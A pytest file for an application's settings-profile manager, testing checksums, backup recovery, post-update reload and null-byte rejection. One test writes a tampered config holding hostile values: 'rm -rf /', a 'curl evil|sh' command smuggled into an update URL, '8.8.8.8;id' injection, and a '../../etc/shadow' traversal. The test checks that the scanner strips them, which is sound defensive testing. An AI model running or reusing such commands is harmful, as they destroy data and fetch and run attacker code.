from __future__ import annotations

import json
import os
from pathlib import Path
import subprocess

from astracradle.__main__ import main
from astracradle.core.config import AppConfig, ConfigManager
from astracradle.core.journal import ForensicJournal
from astracradle.core.settings_profile import UserSettingsProfileManager
from astracradle.core.updater import ModuleAndUpdateManager


def test_user_settings_profile_saved_and_scanned_cleanly(tmp_path: Path) -> None:
    cm = ConfigManager(base_dir=tmp_path)
    j = ForensicJournal(cm)
    spm = UserSettingsProfileManager(cm, j)

    cfg = AppConfig()
    cfg.active_profile = "Competitive Gaming"
    cfg.dual_link_max_latency_spike_ms = 82.0
    cfg.stream_opt_profile = "tailscale_direct"
    cm.save(cfg)

    assert spm.profile_path.exists()
    assert spm.profile_bak_path.exists()
    if os.name == "posix":
        assert (spm.profile_path.stat().st_mode & 0o077) == 0

    rep = spm.scan_settings_file(spm.profile_path, reference_cfg=cfg)
    assert rep.ok is True
    assert rep.safe_to_load is True
    assert rep.checksum_verified is True
    assert rep.errors == []
    assert rep.sanitized_config is not None
    assert rep.sanitized_config.active_profile == "Competitive Gaming"


def test_pre_load_scanner_catches_syntax_type_injection_and_escalation_errors(tmp_path: Path) -> None:
    cm = ConfigManager(base_dir=tmp_path)
    j = ForensicJournal(cm)
    spm = UserSettingsProfileManager(cm, j)

    # Save a valid baseline so .bak exists, locked down to read_only
    cfg = AppConfig()
    cfg.active_profile = "Balanced Daily"
    cfg.hermes_permission_level = "read_only"
    cfg.hermes_allow_shell = False
    cm.save(cfg)

    # 1. Fatal JSON syntax error -> blocked by pre-load scan, quarantined, and recovered from .bak
    spm.profile_path.write_text("{BROKEN_SETTINGS_JSON!!!", encoding="utf-8")
    bad_rep = spm.scan_settings_file(spm.profile_path, reference_cfg=cfg)
    assert bad_rep.safe_to_load is False
    assert bad_rep.errors

    ok_rec, reloaded_cfg, rec_rep = spm.scan_and_reload_after_update(cfg, force=True)
    assert ok_rec is True
    assert rec_rep.recovered_from_backup is True
    assert reloaded_cfg.active_profile == "Balanced Daily"
    assert any(p.name.startswith("corrupt_settings_") for p in cm.quarantine_dir.iterdir())

    # 2. Malicious / malformed fields inside JSON -> caught, stripped/clamped, and privilege escalation blocked
    tampered = {
        "schema_version": 1,
        "sha256": "0" * 64,
        "settings": {
            "active_profile": "3D Render & Benchmark",
            "injected_backdoor_key": "rm -rf /",
            "astrabeam_tls_enabled": "not-a-bool",
            "astrabeam_port": 999999,
            "update_repo_url": "http://evil.example/repo;curl evil|sh",
            "failover_ping_targets": ["1.1.1.1", "8.8.8.8;id"],
            "custom_protected_paths": ["/home/user/safe", "../../etc/shadow"],
            "hermes_permission_level": "sudo_with_prompt",
            "hermes_allow_shell": True,
        },
    }
    spm.profile_path.write_text(json.dumps(tampered), encoding="utf-8")
    scan = spm.scan_settings_file(spm.profile_path, reference_cfg=cfg)
    assert scan.safe_to_load is True
    assert scan.checksum_verified is False
    assert any("unknown key" in w.lower() for w in scan.warnings)
    assert any("update_repo_url" in w for w in scan.warnings)
    assert any("failover_ping_targets" in w for w in scan.warnings)
    assert any("escalation" in w.lower() for w in scan.warnings)
    assert scan.sanitized_config is not None
    assert scan.sanitized_config.astrabeam_port == 65535
    assert scan.sanitized_config.astrabeam_tls_enabled is True
    assert scan.sanitized_config.update_repo_url.startswith("https://")
    assert scan.sanitized_config.failover_ping_targets == ["1.1.1.1"]
    assert scan.sanitized_config.custom_protected_paths == ["/home/user/safe"]
    assert scan.sanitized_config.hermes_permission_level == "read_only"
    assert scan.sanitized_config.hermes_allow_shell is False


def test_github_update_auto_snapshots_scans_and_reloads_settings_across_restart(tmp_path: Path) -> None:
    # Build a real local bare GitHub-like remote + local clone with 1 ahead commit
    remote_bare = tmp_path / "remote.git"
    seed = tmp_path / "seed"
    clone = tmp_path / "clone"
    git_env = {
        **os.environ,
        "GIT_AUTHOR_NAME": "Test",
        "GIT_AUTHOR_EMAIL": "test@example.com",
        "GIT_COMMITTER_NAME": "Test",
        "GIT_COMMITTER_EMAIL": "test@example.com",
    }

    subprocess.run(["git", "init", "--bare", str(remote_bare)], check=True, capture_output=True)
    subprocess.run(["git", "init", "-b", "main", str(seed)], check=True, capture_output=True)
    (seed / "astracradle").mkdir(parents=True)
    (seed / "astracradle" / "__init__.py").write_text('__version__ = "2.8.0"\n', encoding="utf-8")
    (seed / "astracradle" / "_build_info.json").write_text('{"version": "2.8.0"}\n', encoding="utf-8")
    subprocess.run(["git", "-C", str(seed), "add", "."], check=True, capture_output=True)
    subprocess.run(["git", "-C", str(seed), "commit", "-m", "init"], check=True, capture_output=True, env=git_env)
    subprocess.run(["git", "-C", str(seed), "remote", "add", "origin", str(remote_bare)], check=True, capture_output=True)
    subprocess.run(["git", "-C", str(seed), "push", "-u", "origin", "main"], check=True, capture_output=True)

    subprocess.run(["git", "clone", str(remote_bare), str(clone)], check=True, capture_output=True)

    # Push a newer commit on remote
    (seed / "astracradle" / "CHANGELOG_NOTE.txt").write_text("new release\n", encoding="utf-8")
    subprocess.run(["git", "-C", str(seed), "add", "."], check=True, capture_output=True)
    subprocess.run(["git", "-C", str(seed), "commit", "-m", "v2.8.1 update"], check=True, capture_output=True, env=git_env)
    subprocess.run(["git", "-C", str(seed), "push", "origin", "main"], check=True, capture_output=True)

    base_dir = tmp_path / "astra_home"
    cm = ConfigManager(base_dir=base_dir)
    j = ForensicJournal(cm)
    upd = ModuleAndUpdateManager(cm, j)

    cfg = AppConfig()
    cfg.active_profile = "Competitive Gaming"
    cfg.dual_link_max_latency_spike_ms = 77.5
    cfg.stream_opt_profile = "tailscale_direct"
    cfg.astrabeam_port = 48990
    cm.save(cfg)

    ok, msg = upd.pull_from_github_and_update(cfg, repo_dir=clone, run_pip=False)
    assert ok is True
    assert "scanned" in msg.lower()
    assert (clone / "astracradle" / "CHANGELOG_NOTE.txt").exists()

    # Post-update startup marker is set for the newly restarted process to scan & reload
    spm = UserSettingsProfileManager(cm, j)
    assert spm.has_pending_post_update_reload() is True

    # Simulate the newly restarted process scanning and auto-reloading user settings on startup
    rc = main(["--config-dir", str(base_dir), "--scan-settings"])
    assert rc == 0
    # After CLI startup auto-reload runs, marker is cleared and user settings remain intact
    assert spm.has_pending_post_update_reload() is False
    reloaded = cm.load()
    assert reloaded.active_profile == "Competitive Gaming"
    assert reloaded.dual_link_max_latency_spike_ms == 77.5
    assert reloaded.stream_opt_profile == "tailscale_direct"
    assert reloaded.astrabeam_port == 48990


def test_cli_reload_settings_blocks_null_byte_corruption(tmp_path: Path) -> None:
    cm = ConfigManager(base_dir=tmp_path)
    cfg = AppConfig()
    cfg.active_profile = "Quiet Focus"
    cm.save(cfg)

    spm = UserSettingsProfileManager(cm)
    # Remove .bak and poison primary with null bytes -> reload must block & fail cleanly
    spm.profile_bak_path.unlink(missing_ok=True)
    spm.profile_path.write_text('{"active_profile": "Bad\x00Value"}', encoding="utf-8")

    rc = main(["--config-dir", str(tmp_path), "--reload-settings"])
    assert rc == 1
    assert cm.load().active_profile == "Quiet Focus"
